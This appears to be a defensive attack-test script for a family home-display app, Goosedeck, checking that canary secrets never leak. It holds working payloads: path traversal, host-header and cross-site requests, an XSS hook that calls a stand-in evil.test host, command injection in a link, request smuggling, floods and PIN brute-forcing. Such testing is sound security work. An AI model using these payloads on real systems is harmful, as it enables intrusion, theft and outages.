// Attacks a running copy of Goosedeck that holds a made-up family's secrets, and checks that nothing gets out or changes.
//   node tools/test-attacks.mjs             as another app on the display, someone on the Wi-Fi, a child and a flood of requests
//   node tools/test-attacks.mjs BROWSER     as a hostile website, and with every outside feed turned hostile, in a real browser
import { spawn } from 'node:child_process';
import { chmod, mkdir, mkdtemp, readFile, readdir, rm, writeFile } from 'node:fs/promises';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const ROOT = path.join(import.meta.dirname, '..'), BROWSER = process.argv[2], PORT = 8171, EVIL = 8172;
const work = await mkdtemp(path.join(os.tmpdir(), 'goosedeck-attack-')), DATA = path.join(work, 'data');
const nap = ms => new Promise(done => setTimeout(done, ms));
const PASS = '5ec2e7c0ffee5ec2e7c0ffee5ec2e7c0', KEY = `sk-ant-${'canary'.repeat(6)}`, SECRET = 'canary-calendar-address', PIN = '7294';
const HOOK = `<img src=x onerror="window.broken=1;fetch('http://evil.test:${EVIL}/ran')">`;
const jpg = Buffer.concat([Buffer.from('ffd8ffe000104a46494600010100000100010000', 'hex'), Buffer.from('CANARYPHOTO'), Buffer.from('ffd9', 'hex')]);
const put = (name, value) => writeFile(path.join(DATA, name), typeof value === 'string' ? value : JSON.stringify(value));

// What a hostile website serves, and what got through to it.
let ran = 0, told = null;
const evil = http.createServer((req, res) => {
  if (req.url === '/ran') ran++;
  if (req.url === '/told') { let t = ''; req.on('data', d => { t += d; }).on('end', () => { told = JSON.parse(t); }); }
  if (req.url === `/${SECRET}.ics`) {
    // An hour from now, so it's in the week the calendar shows, whatever the day (a day ahead fell into next week on Saturdays).
    const at = t => new Date(t).toISOString().replace(/[-:]/g, '').slice(0, 15) + 'Z';
    return res.end(`BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nUID:1\r\nDTSTART:${at(Date.now() + 3600000)}\r\nDTEND:${at(Date.now() + 7200000)}\r\nSUMMARY:CANARYEVENT ${HOOK}\r\nLOCATION:${HOOK}\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n`);
  }
  res.writeHead(200, { 'Content-Type': 'text/html', 'Access-Control-Allow-Origin': '*' });
  res.end(req.url === '/' ? `<script>(${website})(${PORT})</script>` : '');
});
await new Promise(done => evil.listen(EVIL, '127.0.0.1', done));

await mkdir(path.join(DATA, 'photos'), { recursive: true });
await put('photos/holiday.jpg', jpg.toString('latin1')); await writeFile(path.join(DATA, 'photos/holiday.jpg'), jpg);
await put('pass', PASS); await put('claude.json', { key: KEY });
await put('settings.json', { setup: true, city: 'Toronto', players: ['Mom', 'Kid', BROWSER ? '<img src=x>' : 'Teen', 'Guest'], calendarUrl: `http://127.0.0.1:${EVIL}/${SECRET}.ics` });
await put('family.json', { shopping: [{ text: `CANARYLIST ${HOOK}`, name: `CANARYLIST ${HOOK}`, done: false }], chores: [{ text: HOOK, name: HOOK, done: '' }], birthdays: [] });
await put('cities.json', [{ id: 1, name: `Town ${HOOK}`, region: HOOK, latitude: 43.7, longitude: -79.4 }]);
await writeFile(path.join(work, 'am'), `#!/bin/sh\nfor a; do printf '[%s]' "$a"; done >> "${work}/am.log"\n`); await chmod(path.join(work, 'am'), 0o755);
if (BROWSER) await writeFile(path.join(work, 'feeds.mjs'), `const real = fetch, bad = v => typeof v === 'string' ? (/^https?:/.test(v) || !/[a-z] /i.test(v) ? v : v + ${JSON.stringify(HOOK)}) : Array.isArray(v) ? v.map(bad) : v && typeof v === 'object' ? Object.fromEntries(Object.entries(v).map(([k, x]) => [k, k === 'link' && typeof x === 'string' ? 'javascript:window.broken=1' : bad(x)])) : v;
globalThis.fetch = async (...a) => { const r = await real(...a), t = await r.text(); let out = t; try { out = JSON.stringify(bad(JSON.parse(t))); } catch {} return new Response([204, 304].includes(r.status) ? null : out, { status: r.status, headers: r.headers }); };`);

const launch = port => spawn(process.execPath, [...(BROWSER ? ['--import', new URL(`file:///${path.join(work, 'feeds.mjs').replaceAll('\\', '/').replace(/^\//, '')}`).href] : []), path.join(ROOT, 'screens/server.js')], { env: { ...process.env, PORT: port, GOOSEDECK_DATA: DATA, PATH: `${work}${path.delimiter}${process.env.PATH}` }, stdio: ['ignore', 'ignore', 'inherit'] });
const server = launch(PORT);
let ended = false; server.on('exit', () => { ended = true; });

let tries = 0, failed = 0;
const groups = [];
const start = who => { groups.push({ who, tries: 0, through: [] }); };
const attempt = (what, stopped) => { const g = groups.at(-1); tries++; g.tries++; if (!stopped) { failed++; g.through.push(what); console.log(`GOT THROUGH  ${g.who}: ${what}`); } };
// Sends exactly what it's given, with nothing tidied up on the way.
const ask = (url, { method = 'GET', headers = {}, body, host = '127.0.0.1', port = PORT } = {}) => new Promise(done => {
  const req = http.request({ host, port, path: url, method, headers, timeout: 20000, agent: false }, res => {
    const parts = []; res.on('data', d => parts.push(d)).on('end', () => done({ status: res.statusCode, text: Buffer.concat(parts).toString('latin1'), headers: res.headers })).on('error', () => done({ status: 0, text: '', headers: {} }));
  });
  req.on('error', () => done({ status: 0, text: '', headers: {} })).on('timeout', () => req.destroy());
  req.end(body);
});
const mine = { 'x-pass': PASS }, json = { 'content-type': 'application/json' };
const post = (name, body, headers = mine) => ask(`/api/${name}`, { method: 'POST', headers: { ...json, ...headers }, body: typeof body === 'string' || Buffer.isBuffer(body) ? body : JSON.stringify(body) });
const leaks = r => /canary|holiday\.jpg|Teen/i.test(r.text) || r.text.includes(PASS) || (r.headers['set-cookie'] ?? '').toString().includes(PASS);
const everything = async () => { let all = ''; for (const f of ['settings.json', 'family.json', 'claude.json', 'pass', 'parents.json', 'earned.json', 'scores.json']) all += await readFile(path.join(DATA, f), 'utf8').catch(() => '-'); return all + (await readdir(path.join(DATA, 'photos'))).join(); };

for (let i = 0; i < 50 && (await ask('/api/health')).status !== 200; i++) await nap(200);
const source = await readFile(path.join(ROOT, 'screens/server.js'), 'utf8');
const names = text => [...text.matchAll(/^ {2}(?:async )?([a-z]+)(?:\(|:)/gm)].map(m => m[1]);
const GETS = names(source.slice(source.indexOf('\nconst api = {'), source.indexOf('// One write at a time'))), POSTS = names(source.slice(source.indexOf('\nconst post = {'), source.indexOf('\nasync function body')));
if (GETS.length < 20 || POSTS.length < 20) throw new Error('Couldn’t find the doors to try');

if (!BROWSER) {
  // The attacks below mean nothing unless the secrets are really there for someone who has the pass.
  const proof = [await ask('/api/calendar', { headers: mine }), await ask('/api/family', { headers: mine }), await ask('/photo/holiday.jpg', { headers: mine }), await ask('/api/photos', { headers: mine })];
  if (!proof.every(leaks)) throw new Error('The made-up family isn’t set up right');
  await post('parents', { what: 'pin', next: PIN });
  await post('parents', { what: 'rules', pin: PIN, on: true, points: 10, minutes: 15, kids: { Kid: 1 } });
  let before = await everything();

  start('Another app on the display');
  const passes = [{}, { 'x-pass': '' }, { 'x-pass': 'undefined' }, { 'x-pass': PASS.slice(0, -1) }, { 'x-pass': PASS.toUpperCase() }, { cookie: 'pass=' }, { cookie: `pass=${PASS.slice(1)}` }, { cookie: `xpass=${PASS}` }, { cookie: 'pass=*' }];
  for (const name of GETS.filter(n => !['health', 'screen'].includes(n))) for (const headers of passes) { const r = await ask(`/api/${name}`, { headers }); attempt(`read ${name}`, r.status === 403 && !leaks(r)); }
  for (const name of POSTS) for (const headers of passes.slice(0, 5)) attempt(`use ${name}`, (await post(name, {}, headers)).status === 403);
  for (const url of ['/', '/index.html', '//', '/x/index.html', '/%69ndex.html', '/x/..', '/x/../', '/index.html/', '/index.html?pass=', '/?pass=x', `/?PASS=${PASS}`, `/?pass=${PASS}x`, '/photo/holiday.jpg', '/photo/x/holiday.jpg', '/%70hoto/holiday.jpg', '/say/0', '/say/lesson?text=hi', '//photo/holiday.jpg', '/./photo/holiday.jpg', '/x/../photo/holiday.jpg', '/api//family', '/API/family', '/api/family/', '/api/family%00', '/%61pi/family', '/;/api/family', '/api/health/../family', '/api/screen/../../api/family', 'http://localhost/api/family'])
    attempt(`open ${url}`, !leaks(await ask(url)));
  for (const url of ['/api/health', '/api/screen', '/api/health?dare=1']) attempt(`learn a secret from ${url}`, !leaks(await ask(url)));

  start('Reaching for files that aren’t offered');
  for (const area of ['photo', 'x', '', 'api', 'public']) for (const file of ['pass', 'claude.json', 'settings.json', 'parents.json', 'server.js', 'update-key.pem', 'package.json'])
    for (const way of [`../${file}`, `..%2f${file}`, `..%2f..%2f${file}`, `%2e%2e/${file}`, `..%5c${file}`, `..%5c..%5c${file}`, `....//${file}`, `%252e%252e%252f${file}`, file, `${file}%00.jpg`]) {
      const r = await ask(`/${area}/${way}`, { headers: mine }); attempt(`/${area}/${way}`, r.status !== 200 || (!leaks({ text: r.text, headers: {} }) && !r.text.includes('import ') && !r.text.includes('KEY-----')));
    }
  for (const name of ['../../evil.jpg', '..\\..\\evil.jpg', '/etc/evil.jpg', 'a/../../../evil.jpg']) { await ask(`/api/photo?name=${encodeURIComponent(name)}`, { method: 'POST', headers: { ...mine, 'content-type': 'image/jpeg' }, body: jpg }); }
  const landed = (await readdir(path.join(DATA, 'photos'))).filter(f => /evil/.test(f)), outside = [...await readdir(DATA), ...await readdir(work)].filter(f => /evil/.test(f));
  attempt('save a photo outside the photo folder', !outside.length && landed.every(f => !/[\\/]/.test(f)));
  for (const f of landed) await rm(path.join(DATA, 'photos', f));
  for (const n of [['../claude.json'], ['../../data/pass'], 'holiday.jpg', [null], [{}]]) attempt(`remove ${JSON.stringify(n)}`, (await post('photoremove', { names: n })).status === 503);

  start('A web address pointed at the display');
  for (const host of ['evil.test', `evil.test:${PORT}`, 'localhost.evil.test', `127.0.0.1.evil.test:${PORT}`, `localhost@evil.test`, '0.0.0.0', '[::1]', '192.168.0.10', ' ', 'localhost:8088:1', 'LOCALHOST.'])
    for (const url of ['/', `/?pass=${PASS}`, '/api/family', '/photo/holiday.jpg']) { const r = await ask(url, { headers: { ...mine, host } }); attempt(`${host}${url}`, r.status !== 200 && !leaks(r)); }

  start('Another website, by hand');
  for (const type of ['text/plain', 'application/x-www-form-urlencoded', 'multipart/form-data', 'application/json; charset=utf-8', 'APPLICATION/JSON', '']) for (const name of POSTS.filter(n => n !== 'photo' && n !== 'hear'))
    attempt(`${name} as ${type || 'nothing'}`, (await post(name, { shopping: [], chores: [], birthdays: [], theme: 'x' }, { ...mine, 'content-type': type })).status !== 200);
  for (const url of ['/', '/api/family', '/api/settings', '/photo/holiday.jpg', '/say/0', '/app.js']) attempt(`load ${url} from another website`, (await ask(url, { headers: { ...mine, 'sec-fetch-site': 'cross-site' } })).status === 403);
  { const r = await ask('/', { headers: mine }); attempt('show the screens inside another page', r.headers['x-frame-options'] === 'DENY'); attempt('read the pass from a page', /HttpOnly/.test(r.headers['set-cookie']) && /SameSite=Strict/.test(r.headers['set-cookie']) && !r.text.includes(PASS)); }
  { const r = await ask('/spotify?code=x&state=y'); attempt('finish a music sign-in nobody started', !leaks(r)); const h = await ask(`/spotify?error=${encodeURIComponent(HOOK)}&state=${encodeURIComponent(HOOK)}`); attempt('put code in the music sign-in page', !h.text.includes('<img')); }
  for (const site of ['*', 'http://evil.test', 'null']) { const r = await ask('/api/family', { headers: { ...mine, origin: site } }); attempt(`be let in as ${site}`, !r.headers['access-control-allow-origin']); }

  start('Secrets, even from inside');
  for (const name of GETS) { const r = await ask(`/api/${name}`, { headers: mine }); const { hash = 'none' } = JSON.parse(await readFile(path.join(DATA, 'parents.json'), 'utf8')); attempt(`${name} gives away a key, address or PIN`, !r.text.includes(KEY) && !r.text.includes(SECRET) && !r.text.includes(PASS) && !r.text.includes(hash)); }

  start('A child without the PIN');
  for (const what of [{ what: 'rules', on: false, points: 5, minutes: 30, kids: {} }, { what: 'rules', on: false, points: 5, minutes: 30, kids: {}, pin: null }, { what: 'rules', on: false, points: 5, minutes: 30, kids: {}, pin: [PIN] }, { what: 'rules', on: false, points: 5, minutes: 30, kids: {}, pin: { length: 4 } }, { what: 'pin', next: '1111' }, { what: 'pin', next: '1111', pin: '' }, { what: 'gift', player: 'Kid' }, { what: 'gift', player: 'Kid', pin: 7295 }, { what: 'buy', player: 'Kid' }, { what: 'buy', player: '__proto__' }, { what: 'buy', player: 'constructor' }, { what: 'earn', player: 'Kid', n: 1000, age: 3 }, { what: 'earn', player: 'Kid', n: -5, age: 3 }, { what: 'earn', player: 'Kid', n: 1.5, age: 3 }, { what: 'earn', player: 'Kid', n: '5', age: 3 }, { what: 'earn', player: '__proto__', n: 5, age: 3 }, { what: 'earn', player: 'Teen', n: 5, age: 3 }, { what: 'reset' }, { what: 'toString' }])
    attempt(JSON.stringify(what), (await post('parents', what)).status === 503);
  const seconds = async () => JSON.parse(await readFile(path.join(DATA, 'earned.json'), 'utf8').catch(() => '{}')).Kid?.seconds ?? 0;
  for (const s of [-600, -1e9, 'x', null, -Infinity]) await post('parents', { what: 'spend', player: 'Kid', seconds: s });
  attempt('gain time by spending less than nothing', await seconds() === 0);
  for (const n of ['Computer', ' computer ', 'COMPUTER']) attempt(`play as ${n}`, (await post('settings', { players: ['Mom', n, 'Guest'] })).status === 503);
  for (const age of [0, -1, undefined, 'x']) await post('parents', { what: 'earn', player: 'Kid', n: 5, age, card: `easy${age}` });
  { const kid = (await (async () => JSON.parse((await ask('/api/scores', { headers: mine })).text).parents)()).bank.Kid; attempt('earn with lessons for younger children', kid.points === 0); }
  before = await everything();

  start('Nonsense and hidden commands');
  for (const change of [{ theme: '<b>' }, { theme: '../x' }, { language: 'xx' }, { __proto__: null, constructor: 1 }, { updateUrl: 'https://evil.test/' }, { calendarUrl: 'file:///etc/passwd' }, { calendarUrl: '/etc/passwd' }, { calendarUrl: path.join(DATA, 'claude.json') }, { calendarUrl: 'http://127.0.0.1:1/' }, { players: ['A'] }, { hidden: ['<b>'] }, { stocks: [{ symbol: '../../x' }] }, { teams: { NHL: [{ id: '../1', name: 'x', words: [] }] } }, { teams: { __proto__x: [] } }, { photoSeconds: 0 }, { photoSeconds: 1e99 }]) attempt(`settings ${JSON.stringify(change)}`, (await post('settings', change)).status === 503);
  attempt('change how everything works underneath', (await post('settings', '{"__proto__":{"players":["x"]}}')).status === 503 && ({}).players === undefined);
  for (const link of ['javascript:alert(1)', 'intent://x#Intent;end', 'file:///sdcard/', 'http://evil.test/', 'content://x', 'data:text/html,x', '-n com.x/.Y', '', null, {}]) attempt(`open ${link}`, (await post('open', { link })).status === 503);
  await post('open', { link: 'https://ok.test/a b;reboot;$(reboot)`id` --ez keep true\n-n com.evil/.X' });
  if (process.platform !== 'win32') { const ran = await readFile(path.join(work, 'am.log'), 'utf8').catch(() => ''); attempt('slip an instruction in through a web link', /^\[start\]\[-a\]\[android\.intent\.action\.VIEW\]\[-d\]\[https:\/\/ok\.test\/[^\]\s]*\]\[-f\]\[0x10800000\]\[--ez\]\[extra_incognito\]\[true\]\[-p\]\[org\.lineageos\.jelly\]$/.test(ran)); }
  for (const p of [{ symbol: '../../v8/x' }, { symbol: 'A&B=1' }, { symbol: '' }, { symbol: ['AAPL'] }].slice(0, 3)) attempt(`watch ${p.symbol}`, (await post('watch', p)).status === 503);
  for (const s of [{ game: 'snake', player: 'Kid', id: 1, score: 1e999 }, { game: '__proto__', player: 'Kid', id: 1, score: 5 }, { game: 'constructor', player: 'Kid', id: 1, score: 5 }, { game: 'snake', player: 'Nobody', id: 1, score: 5 }, { game: 'snake', player: 'Kid', id: 1, score: -1 }]) attempt(`score ${JSON.stringify(s)}`, (await post('score', s)).status === 503);
  for (const b of ['', 'null', '[]', '{', '"x"', '['.repeat(100000), '{"a":'.repeat(30000)]) { const r = await post('settings', b); attempt(`send ${b.slice(0, 5)}`, r.status !== 0 && !/\/screens\/|node:/.test(r.text)); }

  start('Someone on the Wi-Fi');
  const lan = Object.values(os.networkInterfaces()).flat().find(a => a.family === 'IPv4' && !a.internal)?.address;
  if (!lan) throw new Error('No network to attack from');
  attempt('reach the screens from the network', (await ask('/', { host: lan })).status === 0 && (await ask('/api/family', { host: lan })).status === 0);
  attempt('find the phone page while it’s closed', (await ask('/', { host: lan, port: 8089 })).status === 0);
  let link = JSON.parse((await post('photolink', { start: true })).text);
  const [host, port] = link.at.split(':'), there = { host, port: Number(port) }, real = decodeURIComponent(link.qr).length;
  if (!real || !/^\d{6}$/.test(link.code)) throw new Error('The photo page didn’t open');
  for (let i = 0; i < 300; i++) { const guess = `/${[...crypto.getRandomValues(new Uint8Array(16))].map(b => b.toString(16).padStart(2, '0')).join('')}`; attempt('guess the private address', (await ask(guess, there)).status === 404); }
  for (const url of ['/heic.js', '/api/family', '/photo/holiday.jpg', '/../', '//', '/?', '/%2e%2e/data/pass', '/app.js', '/index.html']) { const r = await ask(url, there); attempt(`${url} on the phone page`, !leaks(r) && r.status !== 303); }
  { const wrong = String((Number(link.code) + 1) % 1e6).padStart(6, '0'), codes = Array.from({ length: 60 }, (_, i) => (i === 45 ? link.code : wrong));
    const all = []; for (const c of codes) all.push(await ask('/', { ...there, method: 'POST', body: `code=${c}` })); // the right one comes too late
    attempt('try 60 codes one after another', !all.some(r => r.status === 303)); }
  await nap(800);
  attempt('keep guessing after it closed', (await ask('/', there)).status === 0);
  link = JSON.parse((await post('photolink', { start: true })).text); const again = { host, port: Number(link.at.split(':')[1]) };
  { const wrong = String((Number(link.code) + 1) % 1e6).padStart(6, '0'); const all = await Promise.all(Array.from({ length: 120 }, (_, i) => ask('/', { ...again, method: 'POST', body: `code=${i === 119 ? link.code : wrong}` }))); attempt('try 120 codes at once', !all.some(r => r.status === 303)); }
  await nap(800);
  link = JSON.parse((await post('photolink', { start: true })).text); const third = { host, port: Number(link.at.split(':')[1]) };
  const door = (await ask('/', { ...third, method: 'POST', body: `code=${link.code}` })).headers.location; // from here on, someone who was let in
  if (!door) throw new Error('The right code didn’t work');
  for (const rest of ['/photos', '/holiday.jpg', '/../photo/holiday.jpg', '/api/family', '/..%2fpass', '/list']) attempt(`read ${rest} once let in`, !leaks(await ask(door + rest, third)) && (await ask(door + rest, third)).status === 404);
  for (const [what, body] of [['a web page', Buffer.from(`<html>${HOOK}`)], ['a program', Buffer.from('\x7fELF')], ['nothing', Buffer.alloc(0)], ['a huge file', Buffer.alloc(5_000_000, 255)]]) { const r = await ask(door, { ...third, method: 'POST', headers: { 'content-type': 'image/jpeg' }, body }); attempt(`send ${what} as a photo`, r.status !== 200); }
  for (const method of ['DELETE', 'PUT', 'OPTIONS', 'TRACE']) { await ask(door, { ...third, method }); }
  attempt('remove or replace a photo', (await everything()) === before);
  await post('photolink', { stop: true });

  start('A flood');
  const slow = Array.from({ length: 150 }, () => { const s = net.connect(PORT, '127.0.0.1'); s.on('error', () => {}); s.write('POST /api/settings HTTP/1.1\r\nHost: localhost\r\nContent-Length: 999\r\n'); return s; });
  const t = Date.now(); attempt('150 connections that never finish', (await ask('/api/health')).status === 200 && Date.now() - t < 3000); slow.forEach(s => s.destroy());
  { const many = await Promise.all(Array.from({ length: 1000 }, () => ask('/api/settings', { headers: mine }))); attempt('1,000 requests at once', many.filter(r => r.status === 200).length > 0 && (await ask('/api/health')).status === 200); }
  attempt('20 MB of sound', (await ask('/api/hear', { method: 'POST', headers: { ...mine, 'content-type': 'application/octet-stream' }, body: Buffer.alloc(20_000_000) })).status !== 200);
  attempt('10 MB of settings', (await post('settings', `{"theme":"${'x'.repeat(10_000_000)}"}`)).status !== 200);
  for (const junk of ['GET / HTTP/9.9\r\n\r\n', '\x00\x01\x02\r\n\r\n', `GET /${'a'.repeat(100000)} HTTP/1.1\r\n\r\n`, 'GET /%E0%A4%A HTTP/1.1\r\nHost: localhost\r\n\r\n', 'POST / HTTP/1.1\r\nHost: localhost\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /api/family HTTP/1.1\r\n\r\n']) {
    const back = await new Promise(done => { let all = ''; const s = net.connect(PORT, '127.0.0.1', () => s.write(junk, 'latin1')); s.on('data', d => { all += d; }).on('error', () => done(all)).on('close', () => done(all)); setTimeout(() => s.destroy(), 1500); });
    attempt('broken requests', !leaks({ text: back, headers: {} }) && !ended);
  }
  start('Guessing the PIN');
  const other = launch(PORT + 2); // a second copy with the same PIN, as wrong tries above have already locked the first
  for (let i = 0; i < 50 && (await ask('/api/health', { port: PORT + 2 })).status !== 200; i++) await nap(200);
  const check = pin => ask('/api/parents', { port: PORT + 2, method: 'POST', headers: { ...json, ...mine }, body: JSON.stringify({ what: 'check', pin }) });
  { const all = await Promise.all(Array.from({ length: 200 }, (_, i) => check(String(1000 + i)))); attempt('guess the PIN 200 times at once', all.every(r => r.status === 503) && all.filter(r => /not the PIN/.test(r.text)).length <= 5); }
  attempt('get in with the right PIN while guessing is stopped', (await check(PIN)).status === 503);
  other.kill();

  start('After all of it');
  attempt('something in the family’s data changed', (await everything()) === before);
  attempt('it stopped or restarted', !ended && (await ask('/api/family', { headers: mine })).text.includes('CANARYLIST'));
} else {
  const browser = spawn(BROWSER, ['--headless=new', '--remote-debugging-port=9471', `--user-data-dir=${path.join(work, 'browser')}`, `--host-resolver-rules=MAP evil.test 127.0.0.1`, '--window-size=1280,800', '--autoplay-policy=no-user-gesture-required', 'about:blank'], { stdio: 'ignore' });
  let tab; for (let i = 0; i < 60 && !tab; i++) { await nap(300); tab = await fetch('http://127.0.0.1:9471/json').then(r => r.json()).then(l => l.find(t => t.type === 'page')).catch(() => null); }
  const ws = new WebSocket(tab.webSocketDebuggerUrl); await new Promise(done => { ws.onopen = done; });
  let n = 0; const waiting = new Map(); ws.onmessage = e => { const m = JSON.parse(e.data); waiting.get(m.id)?.(m.result); };
  const tell = (method, params = {}) => new Promise(done => { waiting.set(++n, done); ws.send(JSON.stringify({ id: n, method, params })); });
  const run = async expression => (await tell('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true })).result?.value;
  // The browser is already signed in to the screens, which is the best a hostile website could hope for.
  await tell('Page.enable'); await tell('Page.navigate', { url: `http://127.0.0.1:${PORT}/?pass=${PASS}` }); await nap(6000);

  start('Code hidden in a calendar, a list, a name or the news');
  const shown = [];
  const buttons = await run("[...document.querySelectorAll('nav button')].length");
  for (let i = 0; i < buttons; i++) {
    const name = await run(`(b=>{b.click();return b.textContent.trim()})(document.querySelectorAll('nav button')[${i}])`); let seen;
    for (let k = 0; k < 9 && !seen?.text; k++) { await nap(600); seen = await run(`({ran:!!window.broken, tags:[...document.querySelectorAll('img')].filter(i=>i.getAttribute('src')==='x').length, text:document.body.innerText.toLowerCase().includes('onerror='), links:[...document.querySelectorAll('a')].filter(a=>/^javascript/i.test(a.href)).length})`); }
    if (seen.text) shown.push(name);
    console.log(`   ${name}: hostile text ${seen.text ? 'was shown as plain words' : 'not on this screen'}`);
    attempt(`run on ${name}`, !seen.ran && !seen.tags && !seen.links);
  }
  if (!['Calendar', 'Weather', 'Stocks', 'Family'].every(s => shown.includes(s))) throw new Error('The hostile text wasn’t shown, so this proves nothing');
  attempt('call home', ran === 0);

  start('A hostile website in the display’s browser');
  const before = await everything();
  await tell('Page.navigate', { url: `http://evil.test:${EVIL}/` });
  for (let i = 0; i < 60 && !told; i++) await nap(500);
  if (!told) throw new Error('The hostile website didn’t finish');
  for (const [what, stopped] of told) attempt(what, stopped);
  await tell('Page.navigate', { url: `http://evil.test:${PORT}/?pass=${PASS}` }); await nap(1500);
  attempt('point its own name at the display', !await run("document.querySelector('nav button') !== null"));
  attempt('change the family’s data', (await everything()) === before);
  ws.close(); browser.kill(); await nap(800);
}

// Runs on the hostile website. Each line says what it tried, and whether that was stopped.
async function website(port) {
  const out = [], all = ['http://127.0.0.1:', 'http://localhost:'], late = p => Promise.race([p, new Promise(r => setTimeout(() => r('late'), 4000))]);
  for (const base of all.map(b => b + port)) {
    for (const p of ['/api/family', '/api/settings', '/api/calendar', '/api/photos', '/api/scores', '/']) {
      out.push([`read ${base}${p}`, await late(fetch(base + p, { credentials: 'include' }).then(r => r.text()).then(() => false, () => true)) !== false]);
      out.push([`peek at ${base}${p}`, (await late(fetch(base + p, { mode: 'no-cors', credentials: 'include' }).then(r => r.type === 'opaque', () => true))) !== false]);
    }
    for (const [tag, p] of [['img', '/photo/holiday.jpg'], ['audio', '/say/lesson?text=hi'], ['script', '/api/family'], ['script', '/app.js']]) {
      const e = document.createElement(tag), did = new Promise(r => { e.onload = e.oncanplay = () => r(false); e.onerror = () => r(true); });
      e.src = base + p; document.documentElement.append(e); out.push([`load ${base}${p} as ${tag}`, await late(did) !== false]);
    }
    for (const type of ['text/plain', 'application/json', 'application/x-www-form-urlencoded']) out.push([`change settings as ${type}`, await late(fetch(`${base}/api/settings`, { method: 'POST', credentials: 'include', mode: type === 'application/json' ? 'cors' : 'no-cors', headers: { 'content-type': type }, body: '{"theme":"evil"}' }).then(r => r.type === 'opaque' ? true : false, () => true))]);
    out.push(['send with a beacon', (navigator.sendBeacon(`${base}/api/family`, '{"shopping":[],"chores":[],"birthdays":[]}'), true)]);
    const frame = document.createElement('iframe'); frame.name = 'f' + base.length; document.documentElement.append(frame);
    const form = Object.assign(document.createElement('form'), { method: 'post', action: `${base}/api/family`, enctype: 'text/plain', target: frame.name }), field = document.createElement('input');
    field.name = '{"shopping":[],"chores":[],"birthdays":[],"x":"'; field.value = '"}'; form.append(field); document.documentElement.append(form); form.submit();
    await new Promise(r => setTimeout(r, 800)); out.push(['send a hidden form', true]);
    const inside = document.createElement('iframe'); inside.src = `${base}/`; document.documentElement.append(inside); await new Promise(r => setTimeout(r, 1500));
    let seen = false; try { seen = Boolean(inside.contentDocument?.querySelector('nav')); } catch { /* kept apart */ } out.push([`show ${base} inside its own page`, !seen && inside.contentWindow.length === 0]);
  }
  await fetch('/told', { method: 'POST', body: JSON.stringify(out) });
}

server.kill(); evil.close(); evil.closeAllConnections?.();
await nap(300); await rm(work, { recursive: true, force: true, maxRetries: 5 }).catch(() => {});
console.log(''); for (const g of groups) console.log(`${g.through.length ? 'FAIL' : 'ok  '}  ${g.who}: ${g.tries} tries, ${g.through.length} got through`);
console.log(`${tries} attacks, ${failed} got through`);
process.exit(failed ? 1 : 0);
